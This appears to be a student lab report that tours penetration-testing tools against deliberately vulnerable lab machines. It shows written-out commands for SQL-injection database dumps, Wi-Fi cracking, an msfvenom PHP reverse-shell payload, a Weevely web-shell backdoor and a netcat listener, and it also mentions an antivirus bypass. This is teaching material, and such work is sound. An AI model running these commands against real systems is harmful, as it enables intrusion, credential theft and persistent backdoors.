
## 1. Information Gathering
### 1.1 **Nmap Tool**

Nmap [Network Mapper] is an open-Source tool used for network exploration and security auditing. It can also use for port scanning and also there is a variety of options available in Nmap like Stealth Scan, OS detection Scan, Aggression mode scan and also, we can check the version of the software running in a specific port and Nmap also has built-in scripts which can used to check whether the target system has vulnerabilities. Example: We can check if anonymous ftp login is available in the Target System by adding the following flag –-script=ftp-anon. 

`nmap -sV scanme.nmap.org`

![nmap 1](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/a5be0651-386e-433e-bdc5-5672c7615dc8)

Here `-sV` Flag denotes version scan which will display the version of the software running in the specific port.

`nmap -sV -p80 scanme.nmap.org`

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/56aa8ddc-ccb3-41a6-8399-bd362a6e9dc7)

Here `-p` Flag Denotes the service running on the particular specified port here port 80, If we Specify `-p-` it will scan all the 65535 ports.


***

### 1.2 **Netdiscover**

Netdiscover is a network reconnaissance tool used for passive host discovery. Operating at the link layer, it sends ARP (Address Resolution Protocol) requests to identify and list devices on a local network. Netdiscover can quickly reveal active hosts, their IP addresses, and corresponding MAC addresses, providing valuable information for network mapping and security assessments.

`sudo netdiscover`

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/bdbf7b20-6bfd-4d61-ae02-38a385f31aa5)

***

### 1.3 **dnsenum**

DNSenum is a DNS enumeration tool designed for information gathering in ethical hacking scenarios. It systematically queries DNS servers to discover information about a domain, including subdomains, mail servers, and name servers. The tool employs various techniques such as brute-force, dictionary attacks, and zone transfers to compile a comprehensive list of DNS-related data.

`dnsenum amrita.edu`

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/96981731-0029-44d7-a1a1-bb829533b94b)


![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/17a1e99b-b7b4-46e2-89c7-a013a8504d89)

## 2. Vulnerability Analysis

### 2.1 **Nikto**

Nikto is a popular open-source web server scanner that helps identify potential security vulnerabilities on web servers. It's designed to perform comprehensive tests on web servers to discover common issues and misconfigurations that could be exploited by attackers.

`nikto -h www.webpagetest.org`

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/0c7790bc-d504-43c2-a10d-e76424fb5d01)

To test the https secure website, we need to add the flag `-ssl` and to export the scan result we need to add `-o` flag.

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/0cb3392c-9c96-4ffd-a72f-959444efbd74)

***

### 2.2 **Nmap Scripting Engine (NSE)**

The Nmap Scripting Engine (NSE) is a powerful component of the Nmap (Network Mapper) tool that allows users to automate a variety of tasks during network exploration and security scanning. NSE is designed to extend the functionality of Nmap by enabling users to run scripts to perform tasks beyond traditional port scanning. These scripts can be used to gather additional information about target systems, detect vulnerabilities, or even automate exploitation. Nmap Scripts are written in Lua Language.

Nmap script scan can be done by adding `-sC` flag to the nmap command.

`nmap -sV -sC 10.11.117.86`

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/3fcdef3b-574e-4f01-b43a-9dc68692621f)

We Can check specify scripts for the service by adding flag `--script <script-name>`

`nmap -p21 --script ftp-anon 10.11.117.86`

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/264eaa0f-74ee-46eb-ab12-2e6bc5031b85)

***

### 2.3 **Legion**

Legion tool is a super-extensible and semi-automated network penetration testing framework. Legion is very easy to operate. GUI with panels and a long list of options that allow pentesters to quickly find and exploit attack vectors on hosts. Automatic detection of CVEs (Common Vulnerabilities and Exposures and CPEs (Common Platform Enumeration). For Demonstration Metasploitable 2.0 is used as target Machine.

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/63a76e57-53d1-4021-8837-34d3a2a4f030)

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/8b046922-ac73-44df-8b3f-2cfe38c611f0)


## 3. Web Application Analysis

### 3.1 Gobuster: Web Crawler and Directory Enumeration

Gobuster is an open-source tool designed for scanning web applications to discover hidden files and directories. It is commonly used in penetration testing and ethical hacking activities to identify potential vulnerabilities in web servers. Gobuster works by sending HTTP requests to a target server and analyzing the responses to determine the existence of directories or files that may not be directly accessible through the web interface.

gobuster command format: `gobuster dir -u <target-machine-ip> -w <wordlist-location>`

`gobuster dir -u 10.11.117.86 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x .php,.html,.js`

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/135a2aa7-9475-4961-ac8a-ef504ddba308)

Here `dir` flag denotes directory, `-u` denotes the url, `-w` denotes the wordlist, `-x` denotes the extension.

***

### 3.2 Whatweb

WhatWeb is a reconnaissance tool used for web fingerprinting and information gathering. It analyzes web applications to identify technologies, frameworks, and components used in their construction. By examining HTTP headers, HTML, and other page elements, WhatWeb provides insights into the target's stack, enabling security professionals to assess potential vulnerabilities.

`whatweb -a 1 www.amrita.edu`

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/8c4b3e3b-36b8-4a4f-9fd0-f1d67a8557f2)

***

### 3.3 Burpsuite

Burp Suite is a popular web application security testing tool used for identifying vulnerabilities. It provides features for scanning, crawling, and manipulating web applications during penetration testing. Burp Suite allows security professionals to intercept and modify web traffic, analyze requests and responses, and discover potential security issues like SQL injection and cross-site scripting.

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/43ad8d1e-0f6d-416a-a3e9-5b2bc0eb4d72)

## 4. Database Assessment

### 4.1 SQLMAP

SQLMAP is a powerful open-source penetration testing tool designed for detecting and exploiting SQL injection vulnerabilities in web applications. Developed in Python, it automates the process of identifying and exploiting database vulnerabilities by leveraging a wide range of techniques. SQLMAP supports various database management systems, including MySQL, Oracle, PostgreSQL, and Microsoft SQL Server.

> SQL injection is a cybersecurity vulnerability where attackers insert malicious SQL code into input fields, tricking a database into executing unintended commands. If a web application doesn't properly validate and sanitize user inputs, attackers can manipulate SQL queries, potentially gaining unauthorized access to data, modifying databases, or executing other harmful actions.

For this Demonstration Metasploitable DVWA Server has been hosted and in the SQL Injection Field We are going to extract the entire Database Table entries with the current cookies logined as admin/password credentials.

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/2d479030-3e2e-498c-84e7-a67d72b23538)

In this webpage we got one user credential with the help of that we can able to retrieve the database table.

`sqlmap -u "http://10.11.137.86/dvwa/vulnerabilities/sqli/?id=3&Submit=Submit#" --cookie="PHPSESSID=ac729f0d20984f5bfb92e6ccb58be7c4; security=low"`

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/6287221e-249b-4c5d-a563-6d22878ccd30)

PHPSESSID and Security can be retrieved by inspecting the webpage and navigate to Storage> Cookies

Getting the total database tables for the website:

`sqlmap -u "http://10.11.137.86/dvwa/vulnerabilities/sqli/?id=3&Submit=Submit#" --cookie="PHPSESSID=ac729f0d20984f5bfb92e6ccb58be7c4; security=low" --dbs`

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/7b5dfd4a-4910-427f-b5a4-a89e21fdce23)

`--dbs` flag Denotes all the Databases in the server.

`sqlmap -u "http://10.11.137.86/dvwa/vulnerabilities/sqli/?id=3&Submit=Submit#" --cookie="PHPSESSID=ac729f0d20984f5bfb92e6ccb58be7c4; security=low" -D dvwa --tables`

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/6d6f4eb2-9a5f-4194-8404-8b3d3c1b19cc)

`sqlmap -u "http://10.11.137.86/dvwa/vulnerabilities/sqli/?id=3&Submit=Submit#" --cookie="PHPSESSID=ac729f0d20984f5bfb92e6ccb58be7c4; security=low" -D dvwa -T users --columns`

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/ad823632-77d8-4aef-9632-1a457f4e9891)

`sqlmap -u "http://10.11.137.86/dvwa/vulnerabilities/sqli/?id=3&Submit=Submit#" --cookie="PHPSESSID=ac729f0d20984f5bfb92e6ccb58be7c4; security=low" -D dvwa -T users --dump`

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/5964ce5c-0889-448a-bad7-32e4841a9a65)
![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/5818383d-98b2-4c78-8066-c713696cca3a)

***

## 5. Password Attacks

### 5.1 Hashcat

Hashcat is a popular open-source password recovery tool that uses brute-force and dictionary attacks to crack password hashes. It supports a wide range of hashing algorithms and can utilize the computing power of GPUs for faster cracking. Hashcat is often employed for security audits and penetration testing to assess the strength of passwords and identify potential vulnerabilities in systems. Its versatility and speed make it a valuable tool for cybersecurity professionals.

Hashcat general command syntax is: `hashcat -m value -a value hashfile wordlist`

`-m` flag specfies the hash mode and `-a` flag denotes the attack type.

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/c54a5df1-eb67-4656-99ce-523fd603163b)

`hashcat -m 0 Dictionary_hashes.txt -a 0 /usr/share/wordlists/rockyou.txt`

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/aaa8954e-64fd-4cf2-83d5-8d82588efffb)

***

### 5.2 Hydra

Hydra is a powerful and versatile password-cracking tool used for online attacks against various network protocols. It supports multiple attack types, including brute-force, dictionary attacks, and hybrid attacks, making it effective for gaining unauthorized access to systems and services. Hydra is known for its flexibility, enabling users to target a wide range of protocols such as HTTP, FTP, SSH, and more, making it a popular choice for security professionals and attackers alike in penetration testing and security assessments.

Hydra Syntax Format: `hydra -l <username> -p <password> ftp(type of Service)://<target_ip>`

`-l` Denotes username, `-L` denotes list of usernames.
`-p` Denotes single password, `-P` denotes list of passwords.
Types of Service Can be HTTP, SSH, FTP, etc.

For this Demonstration, we are going to create a new user and trying to brute force ssh Login.
 
![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/d0eff078-8f22-4800-a102-30007b2404d4)

***

### 5.3 JohnTheRipper

John the Ripper is a widely used open-source password cracking tool. It employs various attack methods, such as dictionary attacks and brute force, to discover weak passwords. John the Ripper supports multiple hash algorithms and is known for its speed and versatility in password cracking tasks. It's commonly used by security professionals and penetration testers to assess the strength of passwords and enhance overall system security.

Example: Cracking the Password from id_rsa ssh Private Key

For this Attack there is a module `ssh2john` in JohnTheRipper which will generate the hash for the private key.

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/a0f472cb-f781-4f7b-bfb0-e7b8fef66ea7)

Command to Generate Hash for this Private key is `ssh2john id_rsa > hash.txt `

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/6071d2d2-2fd7-45f8-ade9-df26f17fa155)

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/74e58989-becc-42da-a75f-6ba4582a6c92)

To Crack the Password from the obtained hash, type the following command: `john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt`

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/542fe0d1-ef2a-49ca-8fb0-a2c47b02d86f)

***

## 6. Wireless Attacks

### 6.1 Wifite

Wifite is a Python script used for automated wireless auditing and cracking of WEP, WPA, and WPS encrypted networks. It streamlines the process of scanning and attacking wireless networks by automating tasks like capturing handshakes and performing dictionary or brute-force attacks on password security.

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/850143e3-5ee4-42a5-a985-19d53f155f80)

The Above command will list all the wireless devices we need to choose the device and it performs `deauth` attack on the clients then captures the handshake and try to crack the password by brute force method.

***

### 6.2 Aircrack-ng

Aircrack-ng is a powerful suite of tools for assessing and cracking Wi-Fi security. It includes utilities for capturing wireless packets, analyzing WEP and WPA/WPA2 handshakes, and performing dictionary or brute-force attacks to recover Wi-Fi passwords. Aircrack-ng is widely used by security professionals and ethical hackers to test the vulnerability of wireless networks, helping improve their security.

First step is to change the wireless adapter to monitor mode, type the following command:  `airmon-ng start wlan0 `

To list all the available networks, type the following command: `airodump-ng`

We can see Various wifi with BSSID Channel Number, etc. We can select any BSSID and we can monitor it by typing the command: `airodump-ng -c 10 --bssid of the network -w interface name`

It is showing the information about the station that is connected to us can send the `deauthentication `codes and capture the handshake. For sending the `deauthentication `following the command: `aireplay-ng -0 2 -a _STATION BSSID_ -c _NETWORK BSSID_ wireless interface`. It waits and capture the packet and using the .pcap file we can crack the password.

***

### 6.3 Reaver

Reaver is a command-line tool designed for brute-force attacks on Wi-Fi Protected Setup (WPS) enabled routers. It exploits vulnerabilities in the WPS protocol to recover the router's WPA/WPA2 passphrase. Reaver automates the process by attempting numerous PIN combinations, making it effective against routers with weak or default WPS PINs.

To list all the available networks, type the following command: `sudo airodump-ng wlan0mon`

From the list of Available devices, Choose and Device with BSSID and we give the input to the reaver and tries to brute force the password.

`sudo reaver -i wlan0mon -b 7C:45:D0:0B:60:E8 -v` this command will bruteforce password.

***

## 7. Reverse Engineering

### 7.1 NASM 

NASM (Netwide Assembler) is an assembly language compiler used for x86 and x86-64 architectures. It translates assembly code into machine code, making it essential for low-level programming and system-level development. 

To install NASM, type the following command: `sudo apt install nasm`

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/ef6bb51a-9117-4930-b12b-e3f1605471de)

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/7066c725-4711-43f0-abd5-b81761b84683)

Use NASM to assemble the code and create an executable file and then run the generated executable.
We will get the output as Hello, World!

For reverse engineering purpose we can use tools like objdump or radare2 to get the generated binary.

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/1212c3bd-2ad0-42fc-b099-a0f538bf0f83)

***

### 7.2 Radare2

Radare2 is a powerful open-source framework for reverse engineering, binary analysis, and debugging. It provides a command-line interface and a visual mode for analyzing executable files across various platforms and architectures. Radare2 supports disassembly, debugging, and patching of binaries, making it valuable for security researchers, malware analysts, and developers.

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/faaa26d1-f4f1-4051-b7af-cb45183bcf11)

option `-d`, disassemble from hexpair bytes. For example, 90 corresponds to a nop operation.
And if we want to retrieve the hexadecimal code of an instruction: `rasm2 "<instruction>"`

Create a simple c program for analyzing the working of radare2.

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/b1882ba6-cba3-4ebd-9a22-636a6a0dacc2)

Disassembling the Binary:

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/01747500-102c-4883-905b-16724907e6d8)

***

### 7.3 CLANG

Clang is a C, C++, and Objective-C compiler front end based on the LLVM (Low Level Virtual Machine) compiler infrastructure. It aims to provide fast compilation, excellent diagnostics, and support for various platforms. 

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/781d2311-6955-4a57-bfaa-11788f2fb5e2)

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/00d3a6ee-69be-4335-b83f-e531618b56cb)

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/54a8f7ac-922a-4f49-a5af-ba219c3dca1f)

Optimization: Clang offers various optimization options (-O1, -O2, -O3) to enhance code performance.

***

## 8. Exploitation Tools

### 8.1 Metasploit Framework
Metasploit Framework is a powerful open-source penetration testing tool that helps security professionals identify and exploit vulnerabilities in computer systems. It provides a comprehensive set of pre-built exploits, payloads, and auxiliary modules, making it easier to test and secure systems. Metasploit allows users to simulate real-world cyber-attacks and assess the security posture of networks and applications.

For this Demonstration Metasploitable DVWA Vulnerable Machine is set as the target system and we are going to exploit SMB running in port 139 and gain a privileged Reverse Shell

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/cfc082b0-a8b3-4ee0-9b65-6d6ce1ce258b)

To Launch Metasploit Framework Type `msfconsole` in the terminal

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/09f788ba-c2be-4ca4-9c17-25371afc7019)

To Search Exploit Related to SMB Samba Type the command `search samba` in the msfconsole

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/4fcadde8-35ea-484d-949c-42cf02a25ee5)

We are going to use the exploit number 8 to use that type the following command `use 8`

To Get Description of the exploit type the following command `show info`

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/6a5d93a8-ef24-41ea-bb1b-a64c0d87db90)

Change the Following Parameters that is marked as yes in Required Section, Here `RHOSTS` Denoted the Target Machine IP and `RPORT` denotes the Target machine port.

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/8e72c322-4c72-473a-9141-afaf12ee8c07)

To Verify Our Attack is Successful We can see the IPCONFIG on the shell, and we can see the IP Address of the Target Machine and below is the Target Machine Screenshot.

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/e23f9cd0-8dc1-49ee-93e8-3f680e3227a5)

***

### 8.2 Searchsploit

Searchsploit is a command-line utility within the Metasploit Framework that enables users to search a local repository of known exploits and vulnerabilities. It helps security professionals quickly locate and retrieve relevant exploit code, making it a valuable tool for penetration testing and vulnerability research. Users can search for specific vulnerabilities to identify associated exploit scripts, simplifying the process of testing and securing systems. Though Metasploit is an automated way of attacking a system and give a shell, In Searchsploit we need to search for specific vulnerability, and we need to import to our current Working Directory and find a way to run the exploit in the target system.

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/91f9697a-4113-4d10-a34d-3cd1d7dccee1)

To Use the Exploit in the Search list type the following command `searchsploit -m /location/of/Exploit`

***

### 8.3 msfvenom

Msfvenom is a versatile command-line tool in the Metasploit Framework used for generating customized payloads and shellcode. It allows security professionals to create malicious executables or scripts tailored to exploit specific vulnerabilities. Msfvenom supports various output formats and platforms, enabling the creation of payloads suitable for diverse scenarios, such as remote code execution or privilege escalation during penetration testing and ethical hacking activities.

For this Demonstration, there is a file Upload Vulnerability in Metasploitable DVWA Server, we are going to create a custom payload and upload into the Server and gain meterpreter reverse tcp shell.

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/204a2736-d35b-4336-a3c8-b8335ad0acd4)

This is the Section where file upload vulnerability as only the image is intended to upload as there is no input sanitization we can upload files of any format.

`msfvenom -l payloads` this command will list the total available payloads.

Since the Complete DVWA Website is php format, we are going to use php meterpreter reverse tcp shell, the below command will generate payload.

`msfvenom -p php/meterpreter/reverse_tcp lhost=10.11.137.117 lport=9000 > exploit.php`

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/34d4ba78-f49c-4971-b2dd-3405d4b2dc7e)

open `msfconsole` and use `exploit/multi/handler`

open show options and set the `LHOST` and `LPORT`

Set the Payload to payload/php/meterpreter/reverse_tcp by typing the command `set payload payload/php/meterpreter/reverse_tcp `

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/5c7373d9-c024-473c-a57f-df8d8f4e2524)

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/7da7335e-accf-4727-bac8-050d20fced4c)

Once the handler is running navigate to File Upload Vulnerability webpage and upload the payload, once uploaded location of the payload is displayed, Copy the location and type in the url in the search column to run the exploit.

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/58e44e3f-d10c-41a8-acb6-a62ab1398e02)

***

## 9. Sniffing and Spoofing

### 9.1 macchanger

Macchanger is a command-line tool for changing the MAC (Media Access Control) address of a network interface on a Linux system. It helps enhance privacy and security by allowing users to disguise their device's identity on a network. Macchanger can randomly generate or set a specific MAC address, providing a simple way to avoid tracking and mitigate certain network security risks.

To View the current MAC Address of eth0 type the following command: `macchanger -s eth0`

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/f4be64d3-4f77-4d7e-93d4-8f6b49efcc5d)

To Change the MAC Address of the interface eth0 we need to turn down the eth0 interface, type the following command to perform the mentioned operation: `sudo ifconfig eth0 down`

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/0f9821ad-7b60-43a7-aaa1-57d690535b5c)

To change the Random MAC Address type the following command: `macchanger -r eth0`

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/3ac222cd-6307-448c-9cc3-b80c733d8f96)

To change into specific MAC Address type the following command: `sudo macchanger -m 08:00:27:50:85:c8 eth0`

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/e4986f4c-55a7-4ceb-9dd9-3b165eb23a1b)

***

### 9.2 tcpdump 

Tcpdump is a command-line packet analyzer for Unix-like operating systems. It captures and displays network traffic in real-time or saves it to a file for later analysis. Tcpdump allows users to inspect and filter network packets based on various criteria such as protocols, IP addresses, and ports.

To display the total interfaces available in the system, type the following command: `tcpdump -D`

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/2c522e20-5d7b-499d-8c10-80b2d728e868)

To Choose a following interface and capture traffic and save the traffic, type the following command:`tcpdump -i eth0 -w sample.pcap`

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/f1f9bc2c-23af-4e87-9387-8e52f899fd72)

To Display the Captured Packets, type the following command: sudo tcpdump -r sample.pcap

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/3cb9a675-cd1c-4c15-a52c-0829374d44f1)

***

### 9.3 Wireshark

Wireshark is a graphical network protocol analyzer that captures and inspects packets on a network in real-time. It provides a user-friendly interface to analyze and display detailed information about the data exchanged between devices. Wireshark supports various protocols, allowing users to troubleshoot network issues, identify security threats, and gain insights into network communication.

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/22add8c2-59e2-4c59-a512-1ff477f793d6)

We can any Interface from the list and capture the live network traffic.

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/806d56d8-7bec-4c76-b013-f0d2c5507a79)

***

## 10. Post Exploitation

### 10.1 Weevely

Weevely is a lightweight and stealthy web shell used for penetration testing and ethical hacking. Written in Python, it allows remote access to web servers by creating a backdoor through a single-line PHP script. Weevely provides a command-line interface for executing various commands, file manipulation, and privilege escalation on the target server.

`weevely -help` command will give the format of the weevely command execution.

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/78f69c67-5f1e-414b-be6f-fa41cff503b8)

To Generate the Payload, type the following command: `weevely generate hello vulnerability.php`

Here `hello` is the password for the exploit.

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/23fc08b1-c42b-481f-bfc0-72bdd1fbdd05)

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/bec5504b-c2f9-4072-8b02-ee20b7a87e9e)

Upload the Generated Exploit in DVWA File Upload Vulnerability Column.

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/99d5e81a-fdec-4244-8b04-198d6d93e101)

To get reverse shell, type the following command: `weevely http://10.11.137.86/dvwa/hackable/uploads/vulnerability.php hello`

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/079cb455-e778-49e6-8d07-154dee56815a)

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/104da640-b240-4de7-915b-348e290197a5)

***

### 10.2 Netcat

Netcat, often referred to as "nc," is a versatile networking utility used for reading from and writing to network connections. It can function as a simple TCP or UDP client or server, facilitating data transfer across networks. Netcat is commonly used for port scanning, file transfers, and establishing network connections.

For this Demonstration, we are generating reverse_tcp and upload in the dvwa file upload vulnerability and run netcat to listen and gain shell of the server.

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/2d6bb3f0-e239-4764-a252-5bb91a261b50)

Type the following command to listen the traffic: `nc -lvnp 9000 `

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/6a357cce-c3db-4fea-9e62-b8f3e170f3e8)

***

### 10.3 Powersploit

PowerSploit is a post-exploitation framework for PowerShell, designed for penetration testers and red teamers. It provides a collection of PowerShell scripts to aid in offensive security tasks, including privilege escalation, credential theft, and lateral movement within Windows environments.

`powersploit -h`

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/591fc326-4d47-45fb-bc96-2caccb1e7fa9)


For example, To evade Antivirus in the windows machine we can use AntiVirusBypass Payload from powersploit by sending it to target windows machine and create a listener in the attack machine to receive incoming traffic to spawn a shell.

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/dd09bc2b-9ecc-4f71-a1c9-5f941492e83b)

***

## 11. Forensics

### 11.1 Scalpel

Scalpel is an open-source file carving and data recovery tool used to extract specific file types from corrupted or damaged storage media. Operating at a low level, Scalpel searches for file signatures and headers to reconstruct files, making it effective in retrieving data from fragmented or partially overwritten storage. It is commonly employed in digital forensics and data recovery scenarios where the file system is compromised or inaccessible.

`scalpel -h`

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/973f10f6-7700-4cff-9e4d-6f6b04d5d9d0)


### 11.2 Binwalk

Binwalk is a command-line tool designed for analyzing and extracting information from binary files, including firmware images and other embedded systems data. It identifies file signatures, compression, and encryption within binaries, aiding in reverse engineering and vulnerability analysis. Binwalk is widely used in cybersecurity for examining firmware, identifying hidden files, and uncovering potential security issues in embedded systems and IoT devices.

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/04724f6d-618e-43ac-89e0-90b179a2b733)

Consider the below image, we are going to check whether any hidden files are there in the image. 

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/742c5d6f-d9a8-462b-bf07-c634f6f471ef)

`binwalk hell.jpg`

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/fbcb6519-0858-4865-8435-901caf1cf115)

There is a .txt file embedded to extract the .txt file, type the following command:

`binwalk hell.jpg -e`

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/91851b32-4af4-4b35-91e9-b8d522295e03)

***

### 11.3 Bulk Extractor 

Bulk Extractor is a digital forensics tool designed for extracting valuable information from large datasets. It automatically scans files and unstructured data to identify and catalog artifacts such as email addresses, credit card numbers, and other potential evidence. Bulk Extractor is commonly used in cybersecurity and law enforcement investigations to streamline the process of locating critical information within digital evidence.

`bulk_extractor -h`

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/4f95b233-abe5-429d-a182-a3e2ccc91d7e)

***

## 12. Reporting Tools

### 12.1 Pipal 

Pipal serves as a tool for studying and analyzing password data, offering insights into password security by examining lists and patterns. Its functionality aids in recognizing common or weak passwords, contributing to the assessment of overall password strength and potential vulnerabilities.

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/f4c1fa74-2564-44d0-9ef7-60dddc02f6a8)

Creating a wordlist password.txt and performing its evaluation using pipal tool.

`pipal password.txt`

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/92c15372-fd6e-44c5-8d37-6122c3ed807c)

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/fd77f635-b481-4806-9500-e87c28810213)

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/8d5c5c87-f821-4010-a935-f910c89f6126)

***

### 12.2 Cutycapt

Cutycapt is a command-line utility that allows users to capture screenshots of web pages. It utilizes the WebKit rendering engine to convert HTML or web pages into various image formats. Cutycapt is commonly used in scripting and automated processes for generating website thumbnails, monitoring web content, or creating visual archives.

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/74e14fd2-6282-4239-836b-43be5f413f16)

`cutycapt --url=www.google.com --out=google.png`

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/fb386fee-2283-4872-8d36-115aacde67fc)

`display google.png`

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/93d13474-8a88-4e71-9719-1f35825e2959)

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/1cadacb0-6128-4f7f-b237-24f92b7db232)

***

### 12.3 RecordMyDesktop

RecordMyDesktop is a screen recording application for Linux that allows users to capture desktop activities and create video recordings. It offers options for recording the entire screen or a specific area, along with audio capture. RecordMyDesktop produces output in the Ogg Theora format and is popular for creating tutorials, demonstrations, or sharing desktop sessions on Linux platforms.

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/f860efb3-6c0c-4ed2-a633-7402805d63f8)

***

## 13. Social Engineering Tools

### 13.1 Social Engineering Toolkit (SET)

The Social Engineering Toolkit (SET) is an open-source framework designed for ethical hacking and penetration testing. It automates various social engineering attacks, including phishing, credential harvesting, and malicious website creation. SET provides a user-friendly interface to perform targeted attacks, helping security professionals assess the susceptibility of individuals or organizations to social engineering tactics. Its features include payload creation, email and SMS spoofing, making it a comprehensive tool for testing and improving security awareness.

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/f9800ff8-2045-4cb0-a4c0-e5ca97e791d4)

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/b8595893-bde3-431b-b7b6-bf985c457987)

***

### 13.2 Maltego

Maltego is a powerful open-source intelligence (OSINT) and data visualization tool used for link analysis and information gathering. It enables users to visualize complex relationships between entities on the internet, such as people, organizations, and websites. Maltego aggregates data from various sources, including public databases and social networks, providing a comprehensive view of interconnected information. 

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/e1dcea71-c042-4370-b0cd-ffa0af497b09)

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/ca767e5b-c5b0-4020-8e5e-426cf344ff07)

![image](https://github.com/giridharan-6701/Cyber-Security-Lab/assets/94190302/bb052fe4-c7e1-42c0-b629-de15f8532b71)


